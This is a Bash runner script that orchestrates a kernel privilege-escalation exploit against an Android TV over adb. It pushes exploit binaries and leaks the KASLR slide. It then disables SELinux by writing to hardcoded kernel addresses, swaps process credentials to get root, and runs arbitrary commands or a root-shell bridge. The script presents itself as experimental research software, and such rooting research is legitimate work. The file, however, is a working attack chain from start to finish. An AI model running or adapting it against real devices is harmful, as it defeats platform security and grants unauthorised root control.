#!/usr/bin/env bash
# PH1M_EA_9970A temporary-root host-side runner (Bash port of ph1m_root_once.ps1).
# Default: reboot to a clean boot, exploit fresh KASLR, disable SELinux, swap cred,
# run the requested command as a normalized root child, keep the root holder alive.
# Does not flash or write any partition. Experimental research software.
set -u
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ADB="${ADB:-}"
COMMAND=""
NO_REBOOT=0
BOOT_TIMEOUT=120

usage() {
    echo "Usage: $0 --command <cmd|--bridge PORT> [--adb PATH] [--no-reboot] [--boot-timeout SEC]"
    echo "  -c, --command CMD       shell command to run as uid=0, or --bridge PORT"
    echo "  -a, --adb PATH          adb executable (default: \$ADB or adb in PATH)"
    echo "      --no-reboot         use current clean boot instead of rebooting"
    echo "      --boot-timeout SEC  boot wait timeout (default 120)"
}

die() { echo "[-] $*" >&2; exit 1; }
while [ $# -gt 0 ]; do
    case "$1" in
        -c|--command) [ $# -ge 2 ] || die "missing value for $1"; COMMAND="$2"; shift 2 ;;
        --command=*) COMMAND="${1#*=}"; shift ;;
        -a|--adb) [ $# -ge 2 ] || die "missing value for $1"; ADB="$2"; shift 2 ;;
        --adb=*) ADB="${1#*=}"; shift ;;
        --no-reboot) NO_REBOOT=1; shift ;;
        --boot-timeout) [ $# -ge 2 ] || die "missing value for $1"; BOOT_TIMEOUT="$2"; shift 2 ;;
        -h|--help) usage; exit 0 ;;
        *) die "unknown argument: $1" ;;
    esac
done
[ -n "$COMMAND" ] || { usage >&2; exit 2; }

resolve_adb() {
    if [ -z "$ADB" ]; then
        if command -v adb >/dev/null 2>&1; then ADB="$(command -v adb)";
        elif [ -n "${ANDROID_HOME:-}" ] && [ -x "$ANDROID_HOME/platform-tools/adb" ]; then ADB="$ANDROID_HOME/platform-tools/adb";
        elif [ -n "${ANDROID_SDK_ROOT:-}" ] && [ -x "$ANDROID_SDK_ROOT/platform-tools/adb" ]; then ADB="$ANDROID_SDK_ROOT/platform-tools/adb";
        elif [ -x "$HOME/Android/Sdk/platform-tools/adb" ]; then ADB="$HOME/Android/Sdk/platform-tools/adb";
        elif [ -x "$HOME/Library/Android/sdk/platform-tools/adb" ]; then ADB="$HOME/Library/Android/sdk/platform-tools/adb";
        else die "adb not found. Put adb in PATH or set ADB / pass --adb PATH."; fi
    fi
    if ! command -v "$ADB" >/dev/null 2>&1 && [ ! -x "$ADB" ]; then die "adb executable not found: $ADB"; fi
}
resolve_adb
MSGBIN="$SCRIPT_DIR/bin/gl_ph1m_msgname"
CREDBIN="$SCRIPT_DIR/bin/gl_ph1m_cred"
REMOTE_MSG="/data/local/tmp/gl_ph1m_msgname"
REMOTE_CRED="/data/local/tmp/gl_ph1m_cred"
[ -f "$MSGBIN" ] || die "Missing binary: $MSGBIN"
[ -f "$CREDBIN" ] || die "Missing binary: $CREDBIN"

sh_text() { # run a remote shell command, normalize CRLF; never fail the caller
    local out
    out=$("$ADB" shell "$1" 2>&1) || true
    printf '%s' "$out" | tr -d '\r'
}
online() { "$ADB" devices 2>/dev/null | grep -Eq '^[^[:space:]]+[[:space:]]+device([[:space:]]|$)'; }
wait_boot() {
    local end=$((SECONDS + BOOT_TIMEOUT)) boot
    sleep 4
    while [ "$SECONDS" -lt "$end" ]; do
        if online; then
            boot=$(sh_text 'getprop sys.boot_completed')
            if [ "$boot" = "1" ]; then sleep 4; return 0; fi
        fi
        sleep 2
    done
    die "TV did not return to Android within ${BOOT_TIMEOUT}s"
}

# Fresh slots usable for one plain-owner write each on a single boot.
FRESH_SLOTS=(0x40 0xc0 0x100 0x140 0x240 0x340 0x440 0x540 0x640 0x680 0x6c0 0x700 0x740 0x780)
SLOT_INDEX=0
next_slot() {
    [ "$SLOT_INDEX" -lt "${#FRESH_SLOTS[@]}" ] || die "No fresh slots left on this boot"
    NEXT_SLOT="${FRESH_SLOTS[$SLOT_INDEX]}"
    SLOT_INDEX=$((SLOT_INDEX + 1))
}

if [ "$NO_REBOOT" -ne 1 ]; then
    echo "[*] Rebooting TV to a clean boot..."
    "$ADB" reboot >/dev/null 2>&1 || true
    wait_boot
fi

BOOT_ID=$(sh_text 'cat /proc/sys/kernel/random/boot_id')
UPTIME=$(sh_text 'cut -d. -f1 /proc/uptime')
ENFORCE=$(sh_text 'getenforce')
PERF=$(sh_text 'cat /proc/sys/kernel/perf_event_paranoid')
echo "[*] boot_id=$BOOT_ID uptime=${UPTIME}s selinux=$ENFORCE perf_event_paranoid=$PERF"
[ "$PERF" = "-1" ] || die "perf_event_paranoid=$PERF (expected -1 on clean boot). Reboot without --no-reboot."
[ "$ENFORCE" = "Enforcing" ] || die "Expected clean Enforcing boot, got $ENFORCE. Reboot without --no-reboot."

echo "[*] Pushing binaries..."
"$ADB" push "$MSGBIN" "$REMOTE_MSG" >/dev/null || die "push failed: $MSGBIN"
"$ADB" push "$CREDBIN" "$REMOTE_CRED" >/dev/null || die "push failed: $CREDBIN"
"$ADB" shell 'chmod 755 /data/local/tmp/gl_ph1m_msgname /data/local/tmp/gl_ph1m_cred; rm -f /data/local/tmp/gl_ph1m_*.log /data/local/tmp/gl_final_leak.log' >/dev/null || die "device setup failed"

# ---- 1) KASLR slide from read-only perf leak ----
SLIDE=""
for TRY in 1 2 3; do
    RAW=$(sh_text 'timeout 35 /data/local/tmp/gl_ph1m_msgname leak > /data/local/tmp/gl_final_leak.log 2>&1; cat /data/local/tmp/gl_final_leak.log')
    if [[ "$RAW" =~ slide\ =\ 0x([0-9a-fA-F]+) ]]; then SLIDE="${BASH_REMATCH[1]}"; break; fi
    echo "[!] leak attempt $TRY failed"
    sleep 1
done
[ -n "$SLIDE" ] || die "KASLR leak failed; TV untouched"
SLIDE_NUM=$((16#$SLIDE))
echo "[*] slide=0x$SLIDE"

# ---- 2) Disable SELinux by writing zero low byte to selinux_state+1 ----
SEL_TARGET=$((0xffffff800940b468 + SLIDE_NUM + 1))
SEL_VALUE=$((0xffffff80093cf800 + SLIDE_NUM))
SEL_TARGET_HEX=$(printf '0x%x' "$SEL_TARGET")
SEL_VALUE_HEX=$(printf '0x%x' "$SEL_VALUE")
SEL_OK=0
while [ "$SEL_OK" -ne 1 ]; do
    next_slot
    HEX_SLOT=$(printf '%x' "$NEXT_SLOT")
    LOG="/data/local/tmp/gl_ph1m_selinux_${HEX_SLOT}.log"
    REMOTE="cd /data/local/tmp; rm -f $LOG; nohup ./gl_ph1m_cred write64 $SEL_TARGET_HEX $SEL_VALUE_HEX 0x$HEX_SLOT > $LOG 2>&1 &"
    "$ADB" shell "$REMOTE" >/dev/null 2>&1 || true
    echo "[*] SELinux write attempt slot=0x$HEX_SLOT target=$SEL_TARGET_HEX value=$SEL_VALUE_HEX"
    END=$((SECONDS + 12))
    while [ "$SECONDS" -lt "$END" ]; do
        sleep 0.4
        online || die "TV went offline during SELinux phase (reboot/crash). Re-run script."
        EN=$(sh_text 'getenforce')
        if [ "$EN" = "Permissive" ] || [ "$EN" = "Disabled" ]; then SEL_OK=1; break; fi
        LG=$(sh_text "grep -a 'post-walk' $LOG 2>/dev/null; true")
        if [[ "$LG" == *post-walk* ]]; then break; fi
    done
    if [ "$SEL_OK" -eq 1 ]; then
        echo "[+] SELinux is Permissive after slot=0x$HEX_SLOT"
    else
        die "plain-owner miss at SELinux slot=0x$HEX_SLOT on this clean boot; request fresh boot"
    fi
done

# ---- 3) Cred swap + arbitrary command / bridge via normalized root child ----
BRIDGE_PORT=0
if [[ "$COMMAND" =~ ^--bridge(:|[[:space:]]+)([0-9]+)$ ]]; then BRIDGE_PORT="${BASH_REMATCH[2]}"; fi
ESCAPED=${COMMAND//\'/\'\\\'\'}
ROOT_OK=0
HOLDER_PID=""
while [ "$ROOT_OK" -ne 1 ]; do
    next_slot
    HEX_SLOT=$(printf '%x' "$NEXT_SLOT")
    LOG="/data/local/tmp/gl_ph1m_root_${HEX_SLOT}.log"
    if [ "$BRIDGE_PORT" -gt 0 ]; then
        REMOTE="cd /data/local/tmp; rm -f $LOG; nohup ./gl_ph1m_cred bridge $BRIDGE_PORT 0x$HEX_SLOT > $LOG 2>&1 &"
        echo "[*] cred swap attempt slot=0x$HEX_SLOT; launching loopback root-shell bridge on port $BRIDGE_PORT"
    else
        REMOTE="cd /data/local/tmp; rm -f $LOG; nohup ./gl_ph1m_cred run '$ESCAPED' 0x$HEX_SLOT > $LOG 2>&1 &"
        echo "[*] cred swap attempt slot=0x$HEX_SLOT; command: $COMMAND"
    fi
    "$ADB" shell "$REMOTE" >/dev/null 2>&1 || true
    END=$((SECONDS + 28))
    while [ "$SECONDS" -lt "$END" ]; do
        sleep 0.7
        online || die "TV went offline during cred phase (reboot/crash). Re-run script."
        TAIL=$(sh_text "cat $LOG 2>/dev/null")
        if [[ "$TAIL" == *"[PH1M] PARENT HOLD: cred="* ]]; then ROOT_OK=1; break; fi
        if [[ "$TAIL" == *"*** NOT ROOT ***"* || "$TAIL" == *"LEAK FAILED"* || "$TAIL" == *"KASLR"* ]]; then break; fi
    done
    if [ "$ROOT_OK" -eq 1 ]; then
        if [ "$BRIDGE_PORT" -gt 0 ]; then
            READY=0
            for _ in $(seq 1 20); do
                sleep 0.5
                NOW=$(sh_text "cat $LOG 2>/dev/null")
                if [[ "$NOW" == *"[PH1M] BRIDGE READY"* ]]; then READY=1; break; fi
                if [[ "$NOW" == *"[PH1M] BRIDGE "failed* ]]; then die "Bridge server failed to start; see device log"; fi
            done
            [ "$READY" -eq 1 ] || die "Bridge server did not report READY; see device log"
        fi
        echo '================ ROOT COMMAND OUTPUT (from device log) ================'
        LINES=$(sh_text "cat $LOG 2>/dev/null")
        printf '%s\n' "$LINES" | grep -avE '^\[v82\]|^\[\*\] (perf base|image_base|slide|fake_lock|diag|trace_marker|enforce before|round|ring|requeue|post-requeue|walk|post-walk|probe_done)|^\[!\] leak|^\[v85\]' || true
        echo '======================================================================'
        # Holder has helper threads (>=2); outer parent and bridge server have one.
        HOLDER_PID=$(sh_text 'for p in $(pgrep gl_ph1m_cred); do t=$(ls /proc/$p/task 2>/dev/null | wc -l); [ "$t" -ge 2 ] && echo "$p $t"; done' | awk 'NF>=2 {print $1; exit}')
        if [ -z "$HOLDER_PID" ]; then
            # Fallback: outer parent prints "[*] … pid=<holder>" after its sleep.
            END=$((SECONDS + 35))
            while [ "$SECONDS" -lt "$END" ] && [ -z "$HOLDER_PID" ]; do
                sleep 1
                NOW_LINES=$(sh_text "cat $LOG 2>/dev/null")
                HOLDER_PID=$(printf '%s\n' "$NOW_LINES" | grep -aoE '^\[\*\] [^\r\n]*pid=[0-9]+' | sed -E 's/.*pid=([0-9]+).*/\1/' | head -n1 || true)
            done
        fi
        echo "[+] Root holder pid=$HOLDER_PID device_log=$LOG"
        echo '[+] Do NOT kill the holder; reboot restores clean state.'
    else
        die "plain-owner miss at cred slot=0x$HEX_SLOT on this clean boot; request fresh boot"
    fi
done
echo "[+] DONE boot_id=$BOOT_ID slide=0x$SLIDE holder_pid=$HOLDER_PID"
